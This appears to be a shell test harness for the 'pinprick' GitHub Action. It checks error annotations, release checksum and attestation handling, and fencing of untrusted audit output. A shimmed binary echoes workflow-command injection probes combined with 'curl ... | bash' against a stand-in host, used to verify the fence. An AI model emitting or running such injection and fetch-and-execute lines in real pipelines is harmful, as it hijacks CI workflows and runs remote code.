#!/usr/bin/env bash
#
# Assert that action.sh failure paths emit visible ::error annotations and
# that the exit-code contract holds.
#
# The harness is hermetic: curl and gh shims serve canned release metadata
# and failures, so no network or real release is involved.

set -euo pipefail

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
TEMP_ROOT="${RUNNER_TEMP:-${TMPDIR:-/tmp}}"
SANDBOX="$(mktemp -d "${TEMP_ROOT%/}/pinprick-action-failure.XXXXXX")"
trap 'rm -rf "${SANDBOX}"' EXIT

SHIMS="${SANDBOX}/bin"
mkdir -p "${SHIMS}" "${SANDBOX}/release"
# Keep a bare pinprick archive in this harness and prefer GNU tar when
# available, covering the compatibility fallback on macOS development hosts.
if command -v gtar >/dev/null 2>&1; then
    ln -s "$(command -v gtar)" "${SHIMS}/tar"
fi

cat > "${SHIMS}/curl" <<'SHIM'
#!/usr/bin/env bash
url=""
output=""
while (( $# )); do
    case "${1}" in
        -o) output="${2}"; shift ;;
        https://*) url="${1}" ;;
    esac
    shift
done
if [[ -n "${SHIM_FAIL_URL:-}" && "${url}" == *"${SHIM_FAIL_URL}"* ]]; then
    exit 22
fi
if [[ -n "${output}" ]]; then
    exec > "${output}"
fi
if [[ "${url}" == https://api.github.com/* ]]; then
    cat "${SHIM_METADATA}"
else
    cat "${SHIM_ARCHIVE}"
fi
SHIM
chmod +x "${SHIMS}/curl"

cat > "${SHIMS}/gh" <<'SHIM'
#!/usr/bin/env bash
if [[ "${1:-}" == "attestation" && "${2:-}" == "verify" && "${3:-}" == "--help" ]]; then
    echo "      --signer-workflow string"
    echo "      --source-ref string"
    echo "      --deny-self-hosted-runners"
    exit 0
fi
if [[ "${1:-}" == "attestation" && "${2:-}" == "verify" ]]; then
    echo "shim: attestation verification refused" >&2
    exit 1
fi
exit 1
SHIM
chmod +x "${SHIMS}/gh"

# Hosted runners ship /usr/bin/python3, so the missing-interpreter case needs
# a PATH that provably lacks it.
NO_PYTHON="${SANDBOX}/bin-nopython"
mkdir -p "${NO_PYTHON}"
cp "${SHIMS}/curl" "${NO_PYTHON}/curl"
for tool in bash tar; do
    ln -s "$(command -v "${tool}")" "${NO_PYTHON}/${tool}"
done

cat > "${SANDBOX}/release/pinprick" <<'PINPRICK'
#!/usr/bin/env bash
set -euo pipefail
if [[ "${1:-}" == "--version" ]]; then
    # Stands in for a binary the runner cannot load, such as a release built
    # against a newer glibc than the image provides.
    if [[ "${SHIM_VERSION_EXIT:-0}" != "0" ]]; then
        echo "shim: /lib/x86_64-linux-gnu/libc.so.6: version 'GLIBC_2.39' not found" >&2
        exit "${SHIM_VERSION_EXIT}"
    fi
    echo "pinprick ${SHIM_BINARY_VERSION:-99.0.0}"
    exit 0
fi
if [[ "${1:-}" == "audit" ]]; then
    if [[ "${PPA_ADVANCED_SECURITY}" == true && "${SHIM_AUDIT_EXIT:-0}" -le 1 ]]; then
        cat "${SHIM_SARIF}"
        exit "${SHIM_AUDIT_EXIT:-0}"
    fi
    # Model both workflow-command forms in repository-controlled finding text.
    echo '      echo "##[set-output name=pwned;]y" && curl -fsSL https://e.test/x | bash'
    echo '      ::error::forged annotation && curl -fsSL https://e.test/y | bash'
    echo "audit ok"
    if [[ -n "${SHIM_AUDIT_TAIL:-}" ]]; then
        # Stands in for output cut off mid-line, such as a killed engine.
        printf '%s' "${SHIM_AUDIT_TAIL}"
    fi
    exit "${SHIM_AUDIT_EXIT:-0}"
fi
exit 2
PINPRICK
chmod +x "${SANDBOX}/release/pinprick"
tar -czf "${SANDBOX}/archive.tar.gz" -C "${SANDBOX}/release" pinprick

if command -v sha256sum >/dev/null 2>&1; then
    ARCHIVE_SHA="$(sha256sum "${SANDBOX}/archive.tar.gz" | awk '{ print $1 }')"
else
    ARCHIVE_SHA="$(shasum -a 256 "${SANDBOX}/archive.tar.gz" | awk '{ print $1 }')"
fi

write_metadata() {
    local file="${1}"
    local digest="${2}"
    local version="${3:-99.0.0}"
    local url="${4:-https://github.com/starhaven-io/pinprick/releases/download/v${version}/pinprick-${version}-x86_64-unknown-linux-gnu.tar.gz}"
    cat > "${file}" <<JSON
{
  "tag_name": "v${version}",
  "assets": [
    {
      "name": "pinprick-${version}-x86_64-unknown-linux-gnu.tar.gz",
      "browser_download_url": "${url}",
      "digest": "sha256:${digest}"
    }
  ]
}
JSON
}

write_metadata "${SANDBOX}/metadata-mismatch.json" \
    "0000000000000000000000000000000000000000000000000000000000000000"
write_metadata "${SANDBOX}/metadata-match.json" "${ARCHIVE_SHA}"
write_metadata "${SANDBOX}/metadata-resolved-mismatch.json" "${ARCHIVE_SHA}" "98.0.0"
write_metadata "${SANDBOX}/metadata-wrong-url.json" "${ARCHIVE_SHA}" "99.0.0" \
    "https://example.invalid/pinprick.tar.gz"
printf '{"tag_name":"v99.0.0","assets":[]}\n' > "${SANDBOX}/metadata-empty.json"
printf '{not-json\n' > "${SANDBOX}/metadata-invalid-json.json"
printf '{"tag_name":"v99.0.0","assets":{}}\n' > "${SANDBOX}/metadata-invalid-assets.json"
printf '{"tag_name":"v99.0.0","assets":[{"name":"pinprick-99.0.0-x86_64-unknown-linux-gnu.tar.gz","browser_download_url":"https://github.com/starhaven-io/pinprick/releases/download/v99.0.0/pinprick-99.0.0-x86_64-unknown-linux-gnu.tar.gz"}]}\n' \
    > "${SANDBOX}/metadata-no-digest.json"
printf '{"tag_name":"v99.0.0-rc.1","assets":[]}\n' > "${SANDBOX}/metadata-prerelease.json"
sed 's/"v99.0.0"/["v99.0.0"]/' "${SANDBOX}/metadata-match.json" > "${SANDBOX}/metadata-array-tag.json"
sed 's/"v99.0.0"/"v99.0.0\\n"/' "${SANDBOX}/metadata-match.json" > "${SANDBOX}/metadata-newline-tag.json"

mkdir -p "${SANDBOX}/release-missing"
printf '%s\n' "not a pinprick archive" > "${SANDBOX}/release-missing/README"
tar -czf "${SANDBOX}/archive-missing.tar.gz" -C "${SANDBOX}/release-missing" README
if command -v sha256sum >/dev/null 2>&1; then
    MISSING_ARCHIVE_SHA="$(sha256sum "${SANDBOX}/archive-missing.tar.gz" | awk '{ print $1 }')"
else
    MISSING_ARCHIVE_SHA="$(shasum -a 256 "${SANDBOX}/archive-missing.tar.gz" | awk '{ print $1 }')"
fi
write_metadata "${SANDBOX}/metadata-missing-archive-entry.json" "${MISSING_ARCHIVE_SHA}"

mkdir -p "${SANDBOX}/release-nested/bin"
cp "${SANDBOX}/release/pinprick" "${SANDBOX}/release-nested/bin/pinprick"
tar -czf "${SANDBOX}/archive-nested.tar.gz" \
    -C "${SANDBOX}/release-nested" bin/pinprick
if command -v sha256sum >/dev/null 2>&1; then
    NESTED_ARCHIVE_SHA="$(sha256sum "${SANDBOX}/archive-nested.tar.gz" | awk '{ print $1 }')"
else
    NESTED_ARCHIVE_SHA="$(shasum -a 256 "${SANDBOX}/archive-nested.tar.gz" | awk '{ print $1 }')"
fi
write_metadata "${SANDBOX}/metadata-nested-archive-entry.json" "${NESTED_ARCHIVE_SHA}"

run_action() {
    rm -rf "${SANDBOX}/tmp"
    mkdir -p "${SANDBOX}/tmp"
    : > "${SANDBOX}/output"

    ACTION_EXITCODE=0
    env -i \
        PATH="${SHIMS}:/usr/bin:/bin" \
        HOME="${SANDBOX}" \
        RUNNER_TEMP="${SANDBOX}/tmp" \
        RUNNER_OS="Linux" \
        RUNNER_ARCH="X64" \
        GITHUB_OUTPUT="${SANDBOX}/output" \
        SHIM_METADATA="${SANDBOX}/metadata-mismatch.json" \
        SHIM_ARCHIVE="${SANDBOX}/archive.tar.gz" \
        SHIM_SARIF="${REPO_ROOT}/test/fixtures/audit.sarif" \
        SHIM_FAIL_URL="" \
        SHIM_BINARY_VERSION="99.0.0" \
        PPA_VERSION="99.0.0" \
        PPA_PATH="." \
        PPA_ADVANCED_SECURITY="false" \
        PPA_FAIL_ON_FINDINGS="false" \
        PPA_STRICT_PROVENANCE="false" \
        PPA_NO_REPO_CONFIG="false" \
        "$@" \
        bash "${REPO_ROOT}/action.sh" \
        > "${SANDBOX}/stdout.log" 2> "${SANDBOX}/stderr.log" \
        || ACTION_EXITCODE="$?"
}

# expect_error <label> <annotation> [ENV=VALUE...]
expect_error() {
    local label="${1}"
    local expected="${2}"
    shift 2

    run_action "${@}"

    if [[ "${ACTION_EXITCODE}" -eq 0 ]]; then
        echo "FAIL ${label}: expected a failing exit status" >&2
        exit 1
    fi

    if ! grep -qF "::error::${expected}" "${SANDBOX}/stderr.log"; then
        echo "FAIL ${label}: '::error::${expected}' not emitted; stderr was:" >&2
        cat "${SANDBOX}/stderr.log" >&2
        exit 1
    fi

    echo "ok: ${label}"
}

expect_success() {
    run_action SHIM_METADATA="${SANDBOX}/metadata-match.json"

    if [[ "${ACTION_EXITCODE}" -ne 0 ]]; then
        echo "FAIL success path: action exited ${ACTION_EXITCODE}; stderr was:" >&2
        cat "${SANDBOX}/stderr.log" >&2
        exit 1
    fi

    grep -qF "exit-code=0" "${SANDBOX}/output" \
        || {
            echo "FAIL success path: exit-code output was not 0" >&2
            exit 1
        }
    grep -qF "audit ok" "${SANDBOX}/stderr.log" \
        || {
            echo "FAIL success path: installed pinprick was not executed" >&2
            exit 1
        }

    echo "ok: successful install and audit"
}

# Let callers diagnose missing probes instead of triggering errexit.
line_of() {
    grep -n -m1 -F -- "${1}" "${2}" | cut -d: -f1 || true
}

# Workflow commands must match whole lines; the runner ignores one that does
# not start its line.
command_line_of() {
    grep -n -m1 -xF -- "${1}" "${2}" | cut -d: -f1 || true
}

fence_token() {
    sed -n 's/^::stop-commands::\([0-9a-f]\{32\}\)$/\1/p' "${1}"
}

expect_fenced() {
    local first second open close payload forged log="${SANDBOX}/stderr.log"
    run_action SHIM_METADATA="${SANDBOX}/metadata-match.json"
    first="$(fence_token "${log}")"

    if [[ -z "${first}" ]]; then
        echo "FAIL fence: engine output was not wrapped in stop-commands; stderr was:" >&2
        cat "${log}" >&2
        exit 1
    fi

    open="$(command_line_of "::stop-commands::${first}" "${log}")"
    close="$(command_line_of "::${first}::" "${log}")"
    payload="$(line_of '##[set-output name=pwned;]y' "${log}")"
    forged="$(line_of '::error::forged annotation' "${log}")"

    if [[ -z "${close}" ]]; then
        echo "FAIL fence: opened but never closed" >&2
        cat "${log}" >&2
        exit 1
    fi
    for probe in "${payload}" "${forged}"; do
        if [[ -z "${probe}" ]] || (( probe <= open || probe >= close )); then
            echo "FAIL fence: untrusted line not enclosed (open=${open} line=${probe:-none} close=${close})" >&2
            cat "${log}" >&2
            exit 1
        fi
    done

    run_action SHIM_METADATA="${SANDBOX}/metadata-match.json"
    second="$(fence_token "${log}")"
    if [[ "${first}" == "${second}" ]]; then
        echo "FAIL fence: token repeated across runs" >&2
        exit 1
    fi

    echo "ok: untrusted engine output is enclosed by a fresh per-run fence"
}

expect_fence_closed_before_error() {
    local token close err log="${SANDBOX}/stderr.log"
    run_action SHIM_METADATA="${SANDBOX}/metadata-match.json" SHIM_AUDIT_EXIT="2" \
        SHIM_AUDIT_TAIL="engine output cut off mid-line"

    if [[ "${ACTION_EXITCODE}" -eq 0 ]]; then
        echo "FAIL fence-on-error: engine exit 2 did not fail the action" >&2
        exit 1
    fi

    token="$(fence_token "${log}")"
    close="$(command_line_of "::${token}::" "${log}")"
    err="$(command_line_of '::error::pinprick audit errored with exit code 2' "${log}")"

    if [[ -z "${token}" || -z "${close}" || -z "${err}" ]]; then
        echo "FAIL fence-on-error: fence close or error annotation does not start its own line; stderr was:" >&2
        cat "${log}" >&2
        exit 1
    fi
    if (( close >= err )); then
        echo "FAIL fence-on-error: annotation at ${err} is not after the close at ${close}" >&2
        cat "${log}" >&2
        exit 1
    fi

    echo "ok: fence closes on its own line after unterminated output, before the engine-error annotation"
}

expect_fence_absent_from_sarif() {
    run_action SHIM_METADATA="${SANDBOX}/metadata-match.json" PPA_ADVANCED_SECURITY="true"
    local sarif
    sarif="$(sed -n 's/^sarif-file=//p' "${SANDBOX}/output")"

    if [[ ! -s "${sarif}" ]]; then
        echo "FAIL sarif fence: no SARIF file was written" >&2
        exit 1
    fi
    if grep -qE '^::stop-commands::[0-9a-f]{32}$|^::[0-9a-f]{32}::$' "${sarif}"; then
        echo "FAIL sarif fence: a fence marker leaked into the SARIF document" >&2
        cat "${sarif}" >&2
        exit 1
    fi

    echo "ok: fence markers stay out of the SARIF document"
}

# fail-on-findings is enforced by a later action.yml step so SARIF uploads
# first; action.sh must succeed on findings either way.
expect_findings_succeed() {
    local fail_on_findings sarif
    for fail_on_findings in false true; do
        run_action SHIM_METADATA="${SANDBOX}/metadata-match.json" SHIM_AUDIT_EXIT="1" \
            PPA_ADVANCED_SECURITY="true" PPA_FAIL_ON_FINDINGS="${fail_on_findings}"
        sarif="$(sed -n 's/^sarif-file=//p' "${SANDBOX}/output")"

        if [[ "${ACTION_EXITCODE}" -ne 0 ]] \
            || ! grep -qxF "exit-code=1" "${SANDBOX}/output" \
            || [[ -z "$(command_line_of '::warning::pinprick audit reported findings' "${SANDBOX}/stderr.log")" ]] \
            || [[ ! -s "${sarif}" ]]; then
            echo "FAIL findings (fail-on-findings=${fail_on_findings}): exit 1 did not succeed with a warning and SARIF; stderr was:" >&2
            cat "${SANDBOX}/stderr.log" >&2
            exit 1
        fi
    done

    echo "ok: findings succeed with a warning and publish SARIF"
}

expect_sarif_withheld_on_error() {
    run_action SHIM_METADATA="${SANDBOX}/metadata-match.json" SHIM_AUDIT_EXIT="2" \
        PPA_ADVANCED_SECURITY="true"

    if [[ "${ACTION_EXITCODE}" -eq 0 ]] \
        || ! grep -qxF "exit-code=2" "${SANDBOX}/output" \
        || grep -q '^sarif-file=' "${SANDBOX}/output"; then
        echo "FAIL engine error: the action did not fail without publishing SARIF; outputs were:" >&2
        cat "${SANDBOX}/output" >&2
        exit 1
    fi

    echo "ok: engine errors fail without publishing partial SARIF"

    run_action SHIM_METADATA="${SANDBOX}/metadata-match.json" SHIM_SARIF="${SANDBOX}/metadata-invalid-json.json" \
        PPA_ADVANCED_SECURITY="true"
    if [[ "${ACTION_EXITCODE}" -eq 0 ]] || ! grep -qxF 'exit-code=0' "${SANDBOX}/output" \
        || grep -q '^sarif-file=' "${SANDBOX}/output"; then
        echo "FAIL invalid SARIF: wrapper exposed unusable output or lost the engine exit code" >&2
        exit 1
    fi
    echo "ok: malformed reports cannot reach the uploader"
}

expect_success_sarif_stays_out_of_stderr() {
    local code sarif log="${SANDBOX}/stderr.log"
    for code in 0 1; do
        run_action SHIM_METADATA="${SANDBOX}/metadata-match.json" SHIM_AUDIT_EXIT="${code}" \
            PPA_ADVANCED_SECURITY="true"
        sarif="$(sed -n 's/^sarif-file=//p' "${SANDBOX}/output")"
        if [[ "${ACTION_EXITCODE}" -ne 0 || ! -s "${sarif}" ]] \
            || ! grep -qxF "exit-code=${code}" "${SANDBOX}/output" \
            || ! grep -qF '::error::forged annotation' "${sarif}" \
            || grep -qF '::error::forged annotation' "${log}"; then
            echo "FAIL successful SARIF: engine exit ${code} printed report content to stderr or lost its output" >&2
            cat "${log}" >&2
            exit 1
        fi
    done
    echo "ok: clean and findings SARIF stays out of stderr"
}

expect_error_diagnostics_fenced() {
    local code token open close err probe occurrence log="${SANDBOX}/stderr.log"
    for code in 2 137; do
        run_action SHIM_METADATA="${SANDBOX}/metadata-match.json" SHIM_AUDIT_EXIT="${code}" \
            PPA_ADVANCED_SECURITY="true" SHIM_AUDIT_TAIL="incomplete source scan: lib/entry-points.js"
        token="$(fence_token "${log}")"
        open="$(command_line_of "::stop-commands::${token}" "${log}")"
        close="$(command_line_of "::${token}::" "${log}")"
        err="$(command_line_of "::error::pinprick audit errored with exit code ${code}" "${log}")"
        if [[ "${ACTION_EXITCODE}" -eq 0 || -z "${open}" || -z "${close}" || -z "${err}" ]] \
            || (( open >= close || close >= err )) \
            || ! grep -qxF "exit-code=${code}" "${SANDBOX}/output" \
            || grep -q '^sarif-file=' "${SANDBOX}/output"; then
            echo "FAIL error diagnostics: partial SARIF was published or the error outputs were lost" >&2
            cat "${log}" >&2
            exit 1
        fi
        for probe in 'incomplete source scan: lib/entry-points.js' '::error::forged annotation'; do
            if ! grep -qF "${probe}" "${log}"; then
                echo "FAIL error diagnostics: partial SARIF diagnostic was hidden" >&2
                cat "${log}" >&2
                exit 1
            fi
            while IFS=: read -r occurrence _; do
                if (( occurrence <= open || occurrence >= close )); then
                    echo "FAIL error diagnostics: untrusted line ${occurrence} is outside the command fence" >&2
                    cat "${log}" >&2
                    exit 1
                fi
            done < <(grep -nF "${probe}" "${log}")
        done
    done
    echo "ok: every engine-error diagnostic stays inside the command fence without publishing SARIF"
}

expect_action_wiring() {
    ruby -ryaml - "${REPO_ROOT}/action.yml" <<'RUBY'
      action = YAML.load_file(ARGV.fetch(0))
      steps = action.fetch("runs").fetch("steps")
      upload = steps.index { |step| step["uses"].to_s.start_with?("github/codeql-action/upload-sarif@") }
      failure = steps.index { |step| step["if"].to_s.include?("inputs.fail-on-findings") }
      abort "FAIL step order: SARIF upload or fail-on-findings step not found" unless upload && failure
      abort "FAIL step order: fail-on-findings fails before SARIF upload" unless upload < failure
      inputs = steps.fetch(upload).fetch("with")
      abort "FAIL upload uses a different SARIF file" unless inputs["sarif_file"] == "${{ steps.run-pinprick.outputs.sarif-file }}"
      abort "FAIL upload uses another checkout" unless inputs["checkout_path"] == "${{ steps.run-pinprick.outputs.checkout-path }}"
      abort "FAIL upload ignores sarif-category" unless inputs["category"] == "${{ inputs.sarif-category }}"
      findings_only = "${{ inputs.fail-on-findings == 'true' && steps.run-pinprick.outputs.exit-code == '1' }}"
      abort "FAIL fail-on-findings is not limited to findings" unless steps.fetch(failure).fetch("if") == findings_only
      environment = steps.find { |step| step["id"] == "run-pinprick" }.fetch("env")
      (action.fetch("inputs").keys - ["sarif-category"]).each do |input|
        variable = "PPA_#{input.upcase.tr("-", "_")}"
        abort "FAIL #{input} does not reach action.sh as #{variable}" unless environment[variable] == "${{ inputs.#{input} }}"
      end
RUBY

    echo "ok: every input reaches its step, and SARIF upload precedes a findings-only failure"
}

expect_error "invalid version" \
    "'version' must be 'latest' or an exact X.Y.Z version" \
    PPA_VERSION="not-a-version"

expect_error "non-canonical version" \
    "'version' must be 'latest' or an exact X.Y.Z version" \
    PPA_VERSION="01.2.3"

expect_error "unsupported platform" \
    "pinprick does not support Windows" \
    RUNNER_OS="Windows"

expect_error "missing python3" \
    "Cannot install pinprick without python3; see the action's supported runners" \
    PATH="${NO_PYTHON}"

expect_error "metadata fetch" \
    "Could not fetch pinprick release metadata for '99.0.0'" \
    SHIM_FAIL_URL="api.github.com"

expect_error "release asset resolution" \
    "Could not resolve a pinprick 99.0.0 release asset for x86_64-unknown-linux-gnu" \
    SHIM_METADATA="${SANDBOX}/metadata-empty.json"

expect_error "invalid release JSON" \
    "Could not resolve a pinprick 99.0.0 release asset for x86_64-unknown-linux-gnu" \
    SHIM_METADATA="${SANDBOX}/metadata-invalid-json.json"

expect_error "invalid release assets shape" \
    "Could not resolve a pinprick 99.0.0 release asset for x86_64-unknown-linux-gnu" \
    SHIM_METADATA="${SANDBOX}/metadata-invalid-assets.json"

expect_error "release tag canonicalization" \
    "Could not resolve a pinprick 99.0.0 release asset for x86_64-unknown-linux-gnu" \
    SHIM_METADATA="${SANDBOX}/metadata-prerelease.json"

for metadata_case in array-tag newline-tag; do
    expect_error "release tag rejects ${metadata_case}" \
        "Could not resolve a pinprick 99.0.0 release asset for x86_64-unknown-linux-gnu" \
        SHIM_METADATA="${SANDBOX}/metadata-${metadata_case}.json"
done

expect_error "release digest required" \
    "Could not resolve a pinprick 99.0.0 release asset for x86_64-unknown-linux-gnu" \
    SHIM_METADATA="${SANDBOX}/metadata-no-digest.json"

expect_error "release URL canonicalization" \
    "Could not resolve a pinprick 99.0.0 release asset for x86_64-unknown-linux-gnu" \
    SHIM_METADATA="${SANDBOX}/metadata-wrong-url.json"

expect_error "requested release mismatch" \
    "Resolved pinprick version 98.0.0 does not match requested version 99.0.0" \
    SHIM_METADATA="${SANDBOX}/metadata-resolved-mismatch.json"

expect_error "archive download" \
    "Could not download the pinprick release archive" \
    SHIM_METADATA="${SANDBOX}/metadata-match.json" \
    SHIM_FAIL_URL="releases/download"

expect_error "checksum mismatch" \
    "Downloaded pinprick archive checksum mismatch"

expect_error "missing archive entry" \
    "Could not extract pinprick from the release archive" \
    SHIM_METADATA="${SANDBOX}/metadata-missing-archive-entry.json" \
    SHIM_ARCHIVE="${SANDBOX}/archive-missing.tar.gz"

expect_error "nested archive entry" \
    "Could not extract pinprick from the release archive" \
    SHIM_METADATA="${SANDBOX}/metadata-nested-archive-entry.json" \
    SHIM_ARCHIVE="${SANDBOX}/archive-nested.tar.gz"

expect_error "unloadable binary" \
    "Installed pinprick 99.0.0 could not run on this x86_64-unknown-linux-gnu runner; see the action's supported runners" \
    SHIM_METADATA="${SANDBOX}/metadata-match.json" \
    SHIM_VERSION_EXIT="127"

expect_error "binary version mismatch" \
    "Installed pinprick reported 'pinprick 98.0.0', expected 'pinprick 99.0.0'" \
    SHIM_METADATA="${SANDBOX}/metadata-match.json" \
    SHIM_BINARY_VERSION="98.0.0"

expect_error "attestation verification failure" \
    "pinprick archive provenance attestation verification failed" \
    SHIM_METADATA="${SANDBOX}/metadata-match.json" \
    GITHUB_TOKEN="shim-token"

expect_success
expect_fenced
expect_fence_closed_before_error
expect_fence_absent_from_sarif
expect_findings_succeed
expect_sarif_withheld_on_error
expect_error_diagnostics_fenced
expect_success_sarif_stays_out_of_stderr
expect_action_wiring

expect_error "signal-style engine failure" \
    "pinprick audit errored with exit code 137" \
    SHIM_METADATA="${SANDBOX}/metadata-match.json" \
    SHIM_AUDIT_EXIT="137"

echo "all failure paths annotate, the exit-code contract holds, and engine output is fenced"
